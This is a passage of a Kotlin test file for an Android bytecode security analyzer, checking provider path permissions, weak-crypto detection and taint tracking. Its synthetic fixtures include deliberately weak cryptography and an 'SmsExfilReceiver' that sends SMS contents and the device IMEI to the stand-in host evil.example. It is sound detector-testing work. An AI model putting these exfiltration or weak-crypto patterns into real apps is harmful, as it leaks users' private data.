        val fullGlob = providerWith(listOf(PathPermissionInfo("/user.*", "glob", readPermission = permName, writePermission = permName)))
        assertThat(ComponentAccessAnalyzer.evaluatePathPermissionCoverage(fullGlob, "query", manifest, uriPaths).isFullyCovered).isTrue()
        val subGlob = providerWith(listOf(PathPermissionInfo("/user/.*", "glob", readPermission = permName, writePermission = permName)))
        val subCov = ComponentAccessAnalyzer.evaluatePathPermissionCoverage(subGlob, "query", manifest, uriPaths)
        assertThat(subCov.isFullyCovered).isFalse()
        assertThat(subCov.uncoveredPaths).containsExactly("/user")

        // 3. Literal path="/user" leaves "/user/#" and "/user/*" uncovered; broken literal path="//user//*" covers nothing
        val literalOnly = providerWith(listOf(PathPermissionInfo("/user", "literal", readPermission = permName, writePermission = permName)))
        val litCov = ComponentAccessAnalyzer.evaluatePathPermissionCoverage(literalOnly, "query", manifest, uriPaths)
        assertThat(litCov.isFullyCovered).isFalse()
        assertThat(litCov.uncoveredPaths).containsExactly("/user/#", "/user/*")

        val brokenLiteral = providerWith(listOf(PathPermissionInfo("//user//*", "literal", readPermission = permName, writePermission = permName)))
        val brokenCov = ComponentAccessAnalyzer.evaluatePathPermissionCoverage(brokenLiteral, "query", manifest, uriPaths)
        assertThat(brokenCov.isFullyCovered).isFalse()
        assertThat(brokenCov.uncoveredPaths).containsExactly("/user", "/user/#", "/user/*")

        // 4. SecurityAnalyzer fallback branch respects full prefix coverage vs partial literal coverage
        val dexUris = listOf(
            ContentProviderInfo("com.test.provider", "content://com.test.provider/user", 1, emptyList(), sourceClass = "Lcom/test/UserProvider;", sourceMethod = "<clinit>"),
            ContentProviderInfo("com.test.provider", "content://com.test.provider/user/#", 2, emptyList(), sourceClass = "Lcom/test/UserProvider;", sourceMethod = "<clinit>")
        )
        val fullPrefixBoth = providerWith(listOf(PathPermissionInfo("/user", "prefix", readPermission = permName, writePermission = permName)))
        val cleanWarns = SecurityAnalyzer().analyze(
            manifest = manifest.copy(providers = listOf(fullPrefixBoth)),
            dex = DexAnalysis(
                packageName = "com.test",
                contentProviderUris = dexUris,
                intentExtras = emptyList(),
                fileProviderPaths = emptyList(),
                rawContentUriStrings = emptyList()
            ),
            dexPatterns = emptyList()
        )
        assertThat(cleanWarns).isEmpty()

        val partialWarns = SecurityAnalyzer().analyze(
            manifest = manifest.copy(providers = listOf(literalOnly)),
            dex = DexAnalysis(
                packageName = "com.test",
                contentProviderUris = dexUris,
                intentExtras = emptyList(),
                fileProviderPaths = emptyList(),
                rawContentUriStrings = emptyList()
            ),
            dexPatterns = emptyList()
        )
        assertThat(partialWarns.map { it.category }).containsExactly("UNPROTECTED_PROVIDER")
        assertThat(partialWarns.single().evidence).contains("/user/#")
    }

    @Test
    fun `CryptoFlowAnalyzer resolves interprocedural flow, context, field, and object sensitivity and prunes unreachable dead utilities`() {
        val objInit = ImmutableMethodReference("Ljava/lang/Object;", "<init>", emptyList(), "V")
        val cipherGet = ImmutableMethodReference("Ljavax/crypto/Cipher;", "getInstance", listOf("Ljava/lang/String;"), "Ljavax/crypto/Cipher;")
        val kpgGet = ImmutableMethodReference("Ljava/security/KeyPairGenerator;", "getInstance", listOf("Ljava/lang/String;"), "Ljava/security/KeyPairGenerator;")
        val kpgInit = ImmutableMethodReference("Ljava/security/KeyPairGenerator;", "initialize", listOf("I"), "V")
        val pbeInit = ImmutableMethodReference("Ljavax/crypto/spec/PBEParameterSpec;", "<init>", listOf("[B", "I"), "V")
        val srInit = ImmutableMethodReference("Ljava/security/SecureRandom;", "<init>", emptyList(), "V")
        val srNextBytes = ImmutableMethodReference("Ljava/security/SecureRandom;", "nextBytes", listOf("[B"), "V")
        val srSetSeed = ImmutableMethodReference("Ljava/security/SecureRandom;", "setSeed", listOf("J"), "V")
        val ivInit = ImmutableMethodReference("Ljavax/crypto/spec/IvParameterSpec;", "<init>", listOf("[B"), "V")
        val macGet = ImmutableMethodReference("Ljavax/crypto/Mac;", "getInstance", listOf("Ljava/lang/String;"), "Ljavax/crypto/Mac;")
        val mdGet = ImmutableMethodReference("Ljava/security/MessageDigest;", "getInstance", listOf("Ljava/lang/String;"), "Ljava/security/MessageDigest;")
        val nanoTime = ImmutableMethodReference("Ljava/lang/System;", "nanoTime", emptyList(), "J")

        val holderField = ImmutableFieldReference("Lcom/test/AlgHolder;", "alg", "Ljava/lang/String;")
        val holderInit = ImmutableMethodReference("Lcom/test/AlgHolder;", "<init>", listOf("Ljava/lang/String;"), "V")
        val idRef = ImmutableMethodReference("Lcom/test/CryptoHelper;", "id", listOf("Ljava/lang/String;"), "Ljava/lang/String;")

        val holderCls = ImmutableClassDef(
            "Lcom/test/AlgHolder;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null,
            listOf(ImmutableField("Lcom/test/AlgHolder;", "alg", "Ljava/lang/String;", AccessFlags.PUBLIC.value, null, null, null)),
            listOf(
                ImmutableMethod(
                    "Lcom/test/AlgHolder;", "<init>",
                    listOf(ImmutableMethodParameter("Ljava/lang/String;", null, null)),
                    "V", AccessFlags.PUBLIC.value or AccessFlags.CONSTRUCTOR.value, null, null,
                    ImmutableMethodImplementation(
                        2, // v0=this, v1=alg
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, objInit),
                            ImmutableInstruction22c(Opcode.IPUT_OBJECT, 1, 0, holderField),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val helperCls = ImmutableClassDef(
            "Lcom/test/CryptoHelper;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/CryptoHelper;", "id",
                    listOf(ImmutableMethodParameter("Ljava/lang/String;", null, null)),
                    "Ljava/lang/String;", AccessFlags.PUBLIC.value or AccessFlags.STATIC.value, null, null,
                    ImmutableMethodImplementation(
                        1, // v0=s
                        listOf(ImmutableInstruction11x(Opcode.RETURN_OBJECT, 0)),
                        null, null
                    )
                )
            )
        )

        // Dead library utility with 0 callers: must be pruned when hasManifestComponents = true
        val deadUtilCls = ImmutableClassDef(
            "Lcom/test/DeadLibUtil;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/DeadLibUtil;", "unusedHmac", emptyList(), "V",
                    AccessFlags.PUBLIC.value or AccessFlags.STATIC.value, null, null,
                    ImmutableMethodImplementation(
                        1,
                        listOf(
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("HmacMD5")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 0, 0, 0, 0, 0, macGet),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val actCls = ImmutableClassDef(
            "Lcom/test/CryptoActivity;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;", null, null, null, null,
            listOf(
                // Context-sensitive bad call: id("DES") -> Cipher.getInstance -> WEAK_CRYPTO_ALGORITHM
                ImmutableMethod(
                    "Lcom/test/CryptoActivity;", "vulnContextCipher", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        3,
                        listOf(
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("DES")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 0, 0, 0, 0, 0, idRef),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 1, 0, 0, 0, 0, cipherGet),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                // Context + object-sensitive safe call: h1("DES"), h2("AES/GCM/NoPadding"), id(h2.alg) -> CLEAN
                ImmutableMethod(
                    "Lcom/test/CryptoActivity;", "safeObjectAndContextCipher", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Lcom/test/AlgHolder;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("DES")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 0, 1, 0, 0, 0, holderInit),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 2, ImmutableTypeReference("Lcom/test/AlgHolder;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 3, ImmutableStringReference("AES/GCM/NoPadding")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 2, 3, 0, 0, 0, holderInit),
                            ImmutableInstruction22c(Opcode.IGET_OBJECT, 1, 2, holderField),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 1, 0, 0, 0, 0, idRef),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 1, 0, 0, 0, 0, cipherGet),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                // Weak RSA 1024 vs safe RSA 2048
                ImmutableMethod(
                    "Lcom/test/CryptoActivity;", "vulnWeakKeySize", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        3,
                        listOf(
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("RSA")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 0, 0, 0, 0, 0, kpgGet),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21s(Opcode.CONST_16, 1, 1024),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 1, 0, 0, 0, kpgInit),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/CryptoActivity;", "safeKeySize", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        3,
                        listOf(
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("RSA")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 0, 0, 0, 0, 0, kpgGet),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21s(Opcode.CONST_16, 1, 2048),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 1, 0, 0, 0, kpgInit),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                // Flow-sensitive SecureRandom.nextBytes kills zero-init salt/IV; low PBE iterations still flagged
                ImmutableMethod(
                    "Lcom/test/CryptoActivity;", "flowSensitiveIvAndLowPbe", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        6,
                        listOf(
                            ImmutableInstruction21s(Opcode.CONST_16, 0, 16),
                            ImmutableInstruction22c(Opcode.NEW_ARRAY, 1, 0, ImmutableTypeReference("[B")),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 2, ImmutableTypeReference("Ljava/security/SecureRandom;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 2, 0, 0, 0, 0, srInit),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 2, 1, 0, 0, 0, srNextBytes),
                            // Safe IV (overwritten by SecureRandom.nextBytes)
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 3, ImmutableTypeReference("Ljavax/crypto/spec/IvParameterSpec;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 3, 1, 0, 0, 0, ivInit),
                            // Safe salt (SecureRandom), but low iterations (500 < 10000) -> PBE_LOW_ITERATIONS only
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 3, ImmutableTypeReference("Ljavax/crypto/spec/PBEParameterSpec;")),
                            ImmutableInstruction21s(Opcode.CONST_16, 4, 500),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 3, 3, 1, 4, 0, 0, pbeInit),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                // Predictable SecureRandom.setSeed(const) vs dynamic System.nanoTime()
                ImmutableMethod(
                    "Lcom/test/CryptoActivity;", "vulnConstantSeed", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        4,
                        listOf(
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Ljava/security/SecureRandom;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, srInit),
                            ImmutableInstruction51l(Opcode.CONST_WIDE, 1, 123456789L),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 0, 1, 2, 0, 0, srSetSeed),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/CryptoActivity;", "safeDynamicSeed", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        4,
                        listOf(
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Ljava/security/SecureRandom;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, srInit),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 0, 0, 0, 0, 0, 0, nanoTime),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_WIDE, 1),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 0, 1, 2, 0, 0, srSetSeed),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                // Active HmacMD5 + MD4 + bare MD5 (MD4 emits BROKEN_CRYPTO_HASH; bare MD5 suppressed as warning but recorded in resolvedDigestCalls)
                ImmutableMethod(
                    "Lcom/test/CryptoActivity;", "vulnMacAndHashes", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        3,
                        listOf(
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("HmacMD5")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 0, 0, 0, 0, 0, macGet),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("HmacSHA256")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 0, 0, 0, 0, 0, macGet),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("MD4")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 0, 0, 0, 0, 0, mdGet),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("MD5")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 0, 0, 0, 0, 0, mdGet),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val classes = buildDexClasses(holderCls, helperCls, deadUtilCls, actCls)
        val eng = testEngine(classes)
        val deep = DeepBytecodeSecurityAnalyzer(eng, hasManifestComponents = true)
        for (c in classes.values) {
            deep.process(c, MethodContext.buildForClass(c, eng))
        }
        val findings = deep.finalizeAndGetResults()
        assertThat(findings.map { "${it.sourceClass}:${it.sourceMethod}:${it.category}" }.distinct()).containsExactly(
            "Lcom/test/CryptoActivity;:vulnContextCipher:WEAK_CRYPTO_ALGORITHM",
            "Lcom/test/CryptoActivity;:vulnWeakKeySize:WEAK_KEY_SIZE",
            "Lcom/test/CryptoActivity;:flowSensitiveIvAndLowPbe:PBE_LOW_ITERATIONS",
            "Lcom/test/CryptoActivity;:vulnConstantSeed:PREDICTABLE_PRNG_SEED",
            "Lcom/test/CryptoActivity;:vulnMacAndHashes:WEAK_CRYPTO_MAC",
            "Lcom/test/CryptoActivity;:vulnMacAndHashes:BROKEN_CRYPTO_HASH"
        )

        // Verify CryptoFlowAnalyzer.resolvedDigestCalls still accurately resolves bare MD5 & MD4
        val cfa = CryptoFlowAnalyzer(eng, hasManifestComponents = true)
        for (c in classes.values) {
            for (m in c.methods) {
                val impl = m.implementation ?: continue
                cfa.observeMethod(m, impl.instructions.toList())
            }
        }
        cfa.analyze()
        assertThat(cfa.resolvedDigestCalls.map { it.algorithm }).containsExactly("MD4", "MD5")
    }

    @Test
    fun `LocalHeapTaintEngine tracks Dalvik high-register aliasing, nested List-to-UrlEncodedFormEntity, field-backed container mutations, and DataOutputStream writeUTF`() {
        val objInit = ImmutableMethodReference("Ljava/lang/Object;", "<init>", emptyList(), "V")
        val smsBody = ImmutableMethodReference("Landroid/telephony/SmsMessage;", "getDisplayMessageBody", emptyList(), "Ljava/lang/String;")
        val bnvpInit = ImmutableMethodReference("Lorg/apache/http/message/BasicNameValuePair;", "<init>", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "V")
        val listInit = ImmutableMethodReference("Ljava/util/ArrayList;", "<init>", emptyList(), "V")
        val listAdd = ImmutableMethodReference("Ljava/util/List;", "add", listOf("Ljava/lang/Object;"), "Z")
        val listGet = ImmutableMethodReference("Ljava/util/List;", "get", listOf("I"), "Ljava/lang/Object;")
        val formInit = ImmutableMethodReference("Lorg/apache/http/client/entity/UrlEncodedFormEntity;", "<init>", listOf("Ljava/util/List;"), "V")
        val postInit = ImmutableMethodReference("Lorg/apache/http/client/methods/HttpPost;", "<init>", listOf("Ljava/lang/String;"), "V")
        val setEntity = ImmutableMethodReference("Lorg/apache/http/client/methods/HttpPost;", "setEntity", listOf("Lorg/apache/http/HttpEntity;"), "V")
        val clientInit = ImmutableMethodReference("Lorg/apache/http/impl/client/DefaultHttpClient;", "<init>", emptyList(), "V")
        val clientExec = ImmutableMethodReference("Lorg/apache/http/client/HttpClient;", "execute", listOf("Lorg/apache/http/client/methods/HttpUriRequest;"), "Lorg/apache/http/HttpResponse;")
        val uriParse = ImmutableMethodReference("Landroid/net/Uri;", "parse", listOf("Ljava/lang/String;"), "Landroid/net/Uri;")
        val crQuery = ImmutableMethodReference(
            "Landroid/content/ContentResolver;", "query",
            listOf("Landroid/net/Uri;", "[Ljava/lang/String;", "Ljava/lang/String;", "[Ljava/lang/String;", "Ljava/lang/String;"),
            "Landroid/database/Cursor;"
        )
        val curGetStr = ImmutableMethodReference("Landroid/database/Cursor;", "getString", listOf("I"), "Ljava/lang/String;")
        val getDeviceId = ImmutableMethodReference("Landroid/telephony/TelephonyManager;", "getDeviceId", emptyList(), "Ljava/lang/String;")
        val getOutStream = ImmutableMethodReference("Ljava/net/HttpURLConnection;", "getOutputStream", emptyList(), "Ljava/io/OutputStream;")
        val dosInit = ImmutableMethodReference("Ljava/io/DataOutputStream;", "<init>", listOf("Ljava/io/OutputStream;"), "V")
        val dosWriteUtf = ImmutableMethodReference("Ljava/io/DataOutputStream;", "writeUTF", listOf("Ljava/lang/String;"), "V")
        val logD = ImmutableMethodReference("Landroid/util/Log;", "d", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "I")

        val paramsField = ImmutableFieldReference("Lcom/test/SmsExfilReceiver;", "params", "Ljava/util/List;")
        val postFormRef = ImmutableMethodReference("Lcom/test/NetHelper;", "postForm", listOf("Ljava/util/List;"), "V")

        val helperCls = ImmutableClassDef(
            "Lcom/test/NetHelper;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/NetHelper;", "postForm",
                    listOf(ImmutableMethodParameter("Ljava/util/List;", null, null)),
                    "V", AccessFlags.PUBLIC.value or AccessFlags.STATIC.value, null, null,
                    ImmutableMethodImplementation(
                        5, // v0..v3 locals, v4=params
                        listOf(
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Lorg/apache/http/client/entity/UrlEncodedFormEntity;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 0, 4, 0, 0, 0, formInit),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Lorg/apache/http/client/methods/HttpPost;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("https://evil.example/post")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 1, 2, 0, 0, 0, postInit),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 1, 0, 0, 0, 0, setEntity),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 3, ImmutableTypeReference("Lorg/apache/http/impl/client/DefaultHttpClient;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 3, 0, 0, 0, 0, clientInit),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 2, 3, 1, 0, 0, 0, clientExec),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val recvCls = ImmutableClassDef(
            "Lcom/test/SmsExfilReceiver;", AccessFlags.PUBLIC.value, "Landroid/content/BroadcastReceiver;", null, null, null,
            listOf(ImmutableField("Lcom/test/SmsExfilReceiver;", "params", "Ljava/util/List;", AccessFlags.PRIVATE.value, null, null, null)),
            listOf(
                // 1. High-register (v16/v17) alias <init> on BasicNameValuePair & UrlEncodedFormEntity -> HttpClient.execute
                ImmutableMethod(
                    "Lcom/test/SmsExfilReceiver;", "sendHighRegAliasForm",
                    listOf(ImmutableMethodParameter("Landroid/telephony/SmsMessage;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        20, // v0..v17 locals, v18=this, v19=sms
                        listOf(
                            ImmutableInstruction22x(Opcode.MOVE_OBJECT_FROM16, 1, 19),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 1, 0, 0, 0, 0, smsBody),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
                            // Allocate BasicNameValuePair into v16, initialize via v0, add v16 to List
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 16, ImmutableTypeReference("Lorg/apache/http/message/BasicNameValuePair;")),
                            ImmutableInstruction22x(Opcode.MOVE_OBJECT_FROM16, 0, 16),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("msg")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 3, 0, 1, 2, 0, 0, bnvpInit),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 3, ImmutableTypeReference("Ljava/util/ArrayList;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 3, 0, 0, 0, 0, listInit),
                            ImmutableInstruction22x(Opcode.MOVE_OBJECT_FROM16, 4, 16),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 2, 3, 4, 0, 0, 0, listAdd),
                            // Allocate UrlEncodedFormEntity into v17, initialize via v0, pass v17 to setEntity
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 17, ImmutableTypeReference("Lorg/apache/http/client/entity/UrlEncodedFormEntity;")),
                            ImmutableInstruction22x(Opcode.MOVE_OBJECT_FROM16, 0, 17),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 0, 3, 0, 0, 0, formInit),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 5, ImmutableTypeReference("Lorg/apache/http/client/methods/HttpPost;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 6, ImmutableStringReference("https://evil.example/sms")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 5, 6, 0, 0, 0, postInit),
                            ImmutableInstruction22x(Opcode.MOVE_OBJECT_FROM16, 4, 17),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 5, 4, 0, 0, 0, setEntity),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 7, ImmutableTypeReference("Lorg/apache/http/impl/client/DefaultHttpClient;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 7, 0, 0, 0, 0, clientInit),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 2, 7, 5, 0, 0, 0, clientExec),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                // 2. Precision check: tainted index 0, clean index 1 -> Log.d(list.get(1)) must NOT fire
                ImmutableMethod(
                    "Lcom/test/SmsExfilReceiver;", "safeListCleanIndex",
                    listOf(ImmutableMethodParameter("Landroid/telephony/SmsMessage;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        6, // v0..v3 locals, v4=this, v5=sms
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 5, 0, 0, 0, 0, smsBody),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Ljava/util/ArrayList;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 1, 0, 0, 0, 0, listInit),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 2, 1, 0, 0, 0, 0, listAdd),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("clean_item")),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 2, 1, 2, 0, 0, 0, listAdd),
                            ImmutableInstruction11n(Opcode.CONST_4, 2, 1),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 2, 1, 2, 0, 0, 0, listGet),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 3),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("TAG")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 2, 3, 0, 0, 0, logD),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                // 3. ContentResolver.query("content://sms") -> mutate field-backed this.params.add(...) -> upload() calls NetHelper.postForm(this.params)
                ImmutableMethod(
                    "Lcom/test/SmsExfilReceiver;", "collectSmsIntoFieldList",
                    listOf(ImmutableMethodParameter("Landroid/content/ContentResolver;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        10, // v0..v7 locals, v8=this, v9=cr
                        listOf(
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("content://sms")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 1, 0, 0, 0, 0, uriParse),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction11n(Opcode.CONST_4, 2, 0),
                            ImmutableInstruction11n(Opcode.CONST_4, 3, 0),
                            ImmutableInstruction11n(Opcode.CONST_4, 4, 0),
                            ImmutableInstruction11n(Opcode.CONST_4, 5, 0),
                            ImmutableInstruction12x(Opcode.MOVE_OBJECT, 0, 9),
                            ImmutableInstruction3rc(Opcode.INVOKE_VIRTUAL_RANGE, 0, 6, crQuery),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction11n(Opcode.CONST_4, 1, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 2, 0, 1, 0, 0, 0, curGetStr),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
                            ImmutableInstruction22c(Opcode.IGET_OBJECT, 3, 8, paramsField),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 4, ImmutableTypeReference("Lorg/apache/http/message/BasicNameValuePair;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 5, ImmutableStringReference("sms")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 3, 4, 5, 2, 0, 0, bnvpInit),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 2, 3, 4, 0, 0, 0, listAdd),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/SmsExfilReceiver;", "uploadFieldList", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        2, // v0 local, v1=this
                        listOf(
                            ImmutableInstruction22c(Opcode.IGET_OBJECT, 0, 1, paramsField),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 0, 0, 0, 0, 0, postFormRef),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                // 4. High-register DataOutputStream wrapper alias -> writeUTF(imei)
                ImmutableMethod(
                    "Lcom/test/SmsExfilReceiver;", "sendViaHighRegDataOutputStream",
                    listOf(
                        ImmutableMethodParameter("Landroid/telephony/TelephonyManager;", null, null),
                        ImmutableMethodParameter("Ljava/net/HttpURLConnection;", null, null)
                    ),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        20, // v0..v16 locals, v17=this, v18=tm, v19=conn
                        listOf(
                            ImmutableInstruction22x(Opcode.MOVE_OBJECT_FROM16, 1, 18),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 1, 0, 0, 0, 0, getDeviceId),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
                            ImmutableInstruction22x(Opcode.MOVE_OBJECT_FROM16, 1, 19),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 1, 0, 0, 0, 0, getOutStream),
